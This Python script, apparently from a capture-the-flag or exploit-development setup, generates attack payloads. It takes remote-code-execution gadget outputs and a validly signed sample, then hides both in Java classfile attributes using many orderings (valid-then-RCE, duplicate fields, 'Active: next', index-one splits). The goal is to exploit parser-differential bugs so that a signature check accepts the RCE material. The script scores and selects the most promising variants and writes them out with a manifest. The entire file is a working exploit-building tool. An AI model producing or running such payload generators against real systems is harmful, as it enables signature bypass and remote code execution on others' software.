#!/usr/bin/env python3
"""Build a compact queue for Java classfile attribute parser differentials."""
from __future__ import annotations

import binascii
import hashlib
import importlib.util
import json
import re
import struct
import sys
import time
from pathlib import Path
from typing import Any

HERE = Path(__file__).resolve().parent
ORACLE = HERE / "live_logic_bypass_oracle.py"
OUT_ROOT = HERE / "inner-java-class-payloads"


def load_oracle():
    spec = importlib.util.spec_from_file_location("live_logic_bypass_oracle", ORACLE)
    mod = importlib.util.module_from_spec(spec)
    sys.modules[spec.name] = mod
    assert spec.loader is not None
    spec.loader.exec_module(mod)
    return mod


def safe(text: str) -> str:
    return re.sub(r"[^A-Za-z0-9_.-]+", "_", text)[:180]


def latest_b64_files() -> list[Path]:
    files: list[Path] = []
    for root_name in ("rce-gadget-output", "manual-minimal-gadget-output"):
        dirs = sorted((HERE / root_name).glob("*/remote_flag"))
        if dirs:
            files.extend(sorted(dirs[-1].glob("*.b64.txt")))
    if not files:
        raise SystemExit("no remote_flag b64 files found; run RCE gadget builders first")
    return files


def outer_hex(inner: bytes) -> bytes:
    return binascii.hexlify(inner)


def field_value(name: str, value: bytes, value_mode: str) -> bytes:
    if value_mode == "bare":
        return value
    if value_mode == "lines":
        return name.encode("ascii") + b"=" + value
    if value_mode == "nullsep":
        return name.encode("ascii") + b"\x00" + value
    raise ValueError(f"unknown Java classfile value mode {value_mode}")


def fields_text(fields: list[tuple[str, bytes]], value_mode: str) -> bytes:
    sep = b"\n" if value_mode != "nullsep" else b"\x00"
    return sep.join(field_value(name, value, value_mode) for name, value in fields)


class Pool:
    def __init__(self) -> None:
        self.items: list[bytes] = []

    def utf8(self, data: bytes | str) -> int:
        raw = data.encode("utf-8") if isinstance(data, str) else data
        if len(raw) > 65535:
            raise ValueError(f"constant-pool UTF8 too long: {len(raw)}")
        self.items.append(b"\x01" + struct.pack(">H", len(raw)) + raw)
        return len(self.items)

    def class_ref(self, name_index: int) -> int:
        self.items.append(b"\x07" + struct.pack(">H", name_index))
        return len(self.items)

    def bytes(self) -> bytes:
        return struct.pack(">H", len(self.items) + 1) + b"".join(self.items)


def class_attribute(pool: Pool, name: str, data: bytes) -> bytes:
    name_index = pool.utf8(name)
    return struct.pack(">HI", name_index, len(data)) + data


def sourcefile_attribute(pool: Pool, data: bytes) -> bytes:
    attr_name = pool.utf8("SourceFile")
    source_index = pool.utf8(data)
    return struct.pack(">HIH", attr_name, 2, source_index)


def make_class(container_kind: str, groups: list[list[tuple[str, bytes]]], value_mode: str) -> bytes:
    pool = Pool()
    this_name = pool.utf8("Cdx04")
    this_class = pool.class_ref(this_name)
    super_name = pool.utf8("java/lang/Object")
    super_class = pool.class_ref(super_name)
    attrs: list[bytes] = []

    if container_kind == "custom_attrs_field_names":
        for group in groups:
            for name, value in group:
                attrs.append(class_attribute(pool, name, field_value(name, value, value_mode)))
    elif container_kind == "custom_attrs_fixed_name":
        for group in groups:
            for name, value in group:
                attrs.append(class_attribute(pool, "Cdx04", field_value(name, value, value_mode)))
    elif container_kind == "grouped_custom_attrs":
        for idx, group in enumerate(groups):
            attrs.append(class_attribute(pool, f"Group{idx}", fields_text(group, value_mode)))
    elif container_kind == "sourcefile_utf8":
        for group in groups:
            attrs.append(sourcefile_attribute(pool, fields_text(group, value_mode)))
    elif container_kind == "mixed_source_and_custom":
        for group in groups[:1]:
            attrs.append(sourcefile_attribute(pool, fields_text(group, value_mode)))
        for group in groups[1:] or groups[:1]:
            for name, value in group:
                attrs.append(class_attribute(pool, name, field_value(name, value, value_mode)))
    else:
        raise ValueError(f"unknown Java classfile container kind {container_kind}")

    body = b"\xCA\xFE\xBA\xBE" + struct.pack(">HH", 0, 52)
    body += pool.bytes()
    body += struct.pack(">HHH", 0x0021, this_class, super_class)
    body += struct.pack(">H", 0)  # interfaces
    body += struct.pack(">H", 0)  # fields
    body += struct.pack(">H", 0)  # methods
    body += struct.pack(">H", len(attrs)) + b"".join(attrs)
    return body


def score(rec: dict[str, Any]) -> int:
    variant = str(rec.get("rce_variant", ""))
    pattern = str(rec.get("pattern", ""))
    container_kind = str(rec.get("container_kind", ""))
    value_mode = str(rec.get("value_mode", ""))
    value = 0
    if "subprocess_getoutput" in variant:
        value += 180
    if "flagonly" in variant:
        value += 120
    if "noeval" in variant:
        value += 90
    if "manual_noeval" in variant:
        value += 90
    if variant.startswith("p0_"):
        value += 70
    if "_state" in variant:
        value += 35
    if "valid_then_rce" in pattern or "active_next" in pattern or "index_one" in pattern:
        value += 70
    if "rce_then_valid" in pattern:
        value += 35
    if "full_inner" in pattern or "duplicate" in pattern:
        value += 25
    if container_kind in {"custom_attrs_field_names", "custom_attrs_fixed_name", "mixed_source_and_custom"}:
        value += 18
    if value_mode in {"lines", "nullsep"}:
        value += 8
    value -= int(rec.get("body_len", 0)) // 700
    return value


def feature_keys(rec: dict[str, Any]) -> list[str]:
    variant = str(rec.get("rce_variant", ""))
    return [
        f"pattern:{rec.get('pattern')}",
        f"fieldset:{rec.get('fieldset')}",
        f"container_kind:{rec.get('container_kind')}",
        f"value_mode:{rec.get('value_mode')}",
        "style:subprocess_getoutput" if "subprocess_getoutput" in variant else "",
        "style:manual" if "manual_noeval" in variant else "",
        "style:p0" if variant.startswith("p0_") else "",
        "style:state" if "_state" in variant else "",
        "style:flagonly" if "flagonly" in variant else "",
    ]


def add_row(rows: list[tuple[str, str, str, str, bytes]], pattern: str, fieldset: str, container_kind: str, value_mode: str, groups: list[list[tuple[str, bytes]]]) -> None:
    rows.append((pattern, fieldset, container_kind, value_mode, make_class(container_kind, groups, value_mode)))


def make_records(valid_b64: bytes, valid_digest: bytes, rce_b64: bytes) -> list[tuple[str, str, str, str, bytes]]:
    fieldsets = [
        ("save_digest", "Save", "Digest"),
        ("payload_sig", "Payload", "Sig"),
        ("data_hash", "Data", "Hash"),
    ]
    container_kinds = ["custom_attrs_field_names", "custom_attrs_fixed_name", "grouped_custom_attrs", "sourcefile_utf8", "mixed_source_and_custom"]
    value_modes = ["bare", "lines", "nullsep"]
    valid_inner = valid_b64 + valid_digest
    rce_inner = rce_b64 + valid_digest
    rows: list[tuple[str, str, str, str, bytes]] = []
    for container_kind in container_kinds:
        for value_mode in value_modes:
            for fieldset, payload_key, digest_key in fieldsets:
                valid_fields = [(payload_key, valid_b64), (digest_key, valid_digest)]
                rce_fields = [(payload_key, rce_b64), (digest_key, valid_digest)]
                add_row(rows, "java_valid_then_rce_attrs", fieldset, container_kind, value_mode, [valid_fields, rce_fields])
                add_row(rows, "java_rce_then_valid_attrs", fieldset, container_kind, value_mode, [rce_fields, valid_fields])
                add_row(rows, "java_duplicate_attrs_valid_then_rce", fieldset, container_kind, value_mode, [[*valid_fields, *rce_fields]])
                add_row(
                    rows,
                    "java_active_next_split",
                    fieldset,
                    container_kind,
                    value_mode,
                    [[("Current" + payload_key, valid_b64), ("Current" + digest_key, valid_digest), ("Next" + payload_key, rce_b64), ("Next" + digest_key, valid_digest), ("Active", b"next")]],
                )
                add_row(
                    rows,
                    "java_index_one_split",
                    fieldset,
                    container_kind,
                    value_mode,
                    [[(payload_key + "0", valid_b64), (digest_key + "0", valid_digest), (payload_key + "1", rce_b64), (digest_key + "1", valid_digest), ("ActiveIndex", b"1")]],
                )
            add_row(rows, "java_full_inner_valid_then_rce_attrs", "inner", container_kind, value_mode, [[("Inner", valid_inner)], [("Inner", rce_inner)]])
            add_row(rows, "java_full_inner_duplicate_valid_then_rce", "inner", container_kind, value_mode, [[("Inner", valid_inner), ("Inner", rce_inner)]])
            add_row(rows, "java_full_inner_active_next", "inner", container_kind, value_mode, [[("CurrentInner", valid_inner), ("NextInner", rce_inner), ("Active", b"next")]])
            add_row(rows, "java_full_inner_index_one", "inner", container_kind, value_mode, [[("Inner0", valid_inner), ("Inner1", rce_inner), ("ActiveIndex", b"1")]])
    return rows


def main() -> int:
    oracle = load_oracle()
    sample = oracle.SAMPLES[5]
    valid_b64 = sample["b64"].encode("ascii")
    valid_digest = sample["digest"].encode("ascii")

    candidates: list[dict[str, Any]] = []
    for variant_path in latest_b64_files():
        variant_name = variant_path.stem.replace(".b64", "")
        rce_b64 = variant_path.read_bytes().strip()
        for pattern_name, fieldset, container_kind, value_mode, inner in make_records(valid_b64, valid_digest, rce_b64):
            body = outer_hex(inner)
            candidates.append(
                {
                    "label": safe(f"{len(candidates):05d}_java_class_{pattern_name}_{fieldset}_{container_kind}_{value_mode}_{variant_name}.bak"),
                    "body": body,
                    "loader_target": "rce_inner_java_class_attribute",
                    "rce_variant": variant_name,
                    "pattern": pattern_name,
                    "fieldset": fieldset,
                    "container_kind": container_kind,
                    "value_mode": value_mode,
                    "inner_len": len(inner),
                    "body_len": len(body),
                    "body_sha256": hashlib.sha256(body).hexdigest(),
                    "note": "valid signed sample and RCE material are embedded in Java classfile class attributes to target classfile parser selection bugs",
                }
            )

    candidates.sort(key=lambda rec: (-score(rec), rec["body_len"], rec["label"]))
    selected: list[dict[str, Any]] = []
    covered = set()
    selected_hashes = set()
    required = {key for rec in candidates for key in feature_keys(rec) if key}
    for rec in candidates:
        rec_hash = rec["body_sha256"]
        if rec_hash in selected_hashes:
            continue
        gain = len({key for key in feature_keys(rec) if key and key not in covered})
        if gain or len(selected) < 64:
            selected.append(rec)
            selected_hashes.add(rec_hash)
            covered.update(key for key in feature_keys(rec) if key)
        if len(selected) >= 96 and covered >= required:
            break
    for rec in candidates:
        if len(selected) >= 96:
            break
        if rec["body_sha256"] in selected_hashes:
            continue
        selected.append(rec)
        selected_hashes.add(rec["body_sha256"])

    out_dir = OUT_ROOT / time.strftime("%Y%m%d-%H%M%S")
    payload_dir = out_dir / "payloads"
    payload_dir.mkdir(parents=True, exist_ok=True)
    manifest_rows = []
    for idx, rec in enumerate(selected, 1):
        dst = payload_dir / rec["label"]
        dst.write_bytes(rec.pop("body"))
        rec["inner_java_class_rank"] = idx
        rec["inner_java_class_score"] = score(rec)
        rec["selected_file"] = str(dst.relative_to(HERE))
        manifest_rows.append(rec)

    counts: dict[str, dict[str, int]] = {"patterns": {}, "fieldsets": {}, "container_kinds": {}, "value_modes": {}, "variants": {}}
    for rec in manifest_rows:
        for bucket, key_name in (
            ("patterns", str(rec.get("pattern"))),
            ("fieldsets", str(rec.get("fieldset"))),
            ("container_kinds", str(rec.get("container_kind"))),
            ("value_modes", str(rec.get("value_mode"))),
            ("variants", str(rec.get("rce_variant"))),
        ):
            counts[bucket][key_name] = counts[bucket].get(key_name, 0) + 1

    manifest = {
        "sample_id": sample["id"],
        "sample_digest": sample["digest"],
        "candidate_count": len(candidates),
        "selected_count": len(manifest_rows),
        "coverage_feature_count": len(covered),
        "required_feature_count": len(required),
        "counts": counts,
        "selected": manifest_rows,
    }
    (out_dir / "manifest.json").write_text(json.dumps(manifest, ensure_ascii=False, indent=2, sort_keys=True), encoding="utf-8")
    print(json.dumps(manifest, ensure_ascii=False, indent=2, sort_keys=True))
    return 0 if manifest_rows else 1


if __name__ == "__main__":
    raise SystemExit(main())
